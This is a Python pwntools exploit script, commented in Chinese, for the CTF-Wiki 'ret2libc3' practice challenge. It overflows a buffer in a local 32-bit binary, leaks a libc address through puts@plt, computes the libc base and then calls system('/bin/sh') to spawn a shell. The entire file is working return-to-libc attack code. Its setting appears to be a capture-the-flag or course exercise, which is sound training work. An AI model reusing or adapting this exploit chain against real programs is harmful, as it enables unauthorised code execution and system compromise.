#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc3: 没有 system，也没有 "/bin/sh"。

两步:
  1) puts@plt(got['__libc_start_main']) 泄露 libc 地址，然后返回 _start 重新跑 main
  2) 用泄露值算 libc_base，再 system("/bin/sh")

关键:
  - libc.so.6 必须是运行环境里的那一份，否则偏移全错。
      ldd ./ret2libc3
      cp /lib/i386-linux-gnu/libc.so.6 .
  - 本目录的 src/libc-2.23.so 是 CTF-Wiki 原题 libc（Ubuntu 16.04），
    src/libc.so.6 是当前 Ubuntu 24.04 的 glibc 2.39；本脚本用后者。
  - 两次劫持必须在同一个进程里；不要重新 process()。

TODO:
  1. 确认 prompt 文本（这里按课件写 "Can you find it !?"）。
  2. 如果 _start 重入崩溃，把 START 换成 elf.symbols['main']。
  3. 如果 puts 泄露被 \\x00 截断，改用 write@plt。
"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='debug')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2libc3')
LIBC = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'libc.so.6')

BINARY     = BIN
LIBC_PATH  = LIBC
OFFSET     = 0x6c + 4
PROMPT     = b'Can you find it !?'


def main():
    elf  = ELF(BINARY)
    libc = ELF(LIBC_PATH)

    puts_plt   = elf.plt['puts']
    libc_start = elf.got['__libc_start_main']
    start      = elf.symbols['_start']      # 崩溃时换成 elf.symbols['main']

    log.info(f'puts@plt = {puts_plt:#x}')
    log.info(f'__libc_start_main@got = {libc_start:#x}')
    log.info(f'_start = {start:#x}')

    sh = process(BINARY)

    # ---- stage 1: leak -------------------------------------------------
    payload1  = b'A' * OFFSET
    payload1 += p32(puts_plt)
    payload1 += p32(start)
    payload1 += p32(libc_start)
    sh.sendlineafter(PROMPT, payload1)

    leak = u32(sh.recv(4))
    libc_base = leak - libc.symbols['__libc_start_main']
    system = libc_base + libc.symbols['system']
    binsh  = libc_base + next(libc.search(b'/bin/sh'))

    log.success(f'leak          = {leak:#x}')
    log.success(f'libc_base     = {libc_base:#x}')
    log.success(f'system        = {system:#x}')
    log.success(f'"/bin/sh"     = {binsh:#x}')

    # ---- stage 2: system("/bin/sh") ------------------------------------
    payload2  = b'A' * OFFSET
    payload2 += p32(system) + p32(0xdeadbeef) + p32(binsh)
    sh.sendlineafter(PROMPT, payload2)

    sh.interactive()


if __name__ == '__main__':
    main()
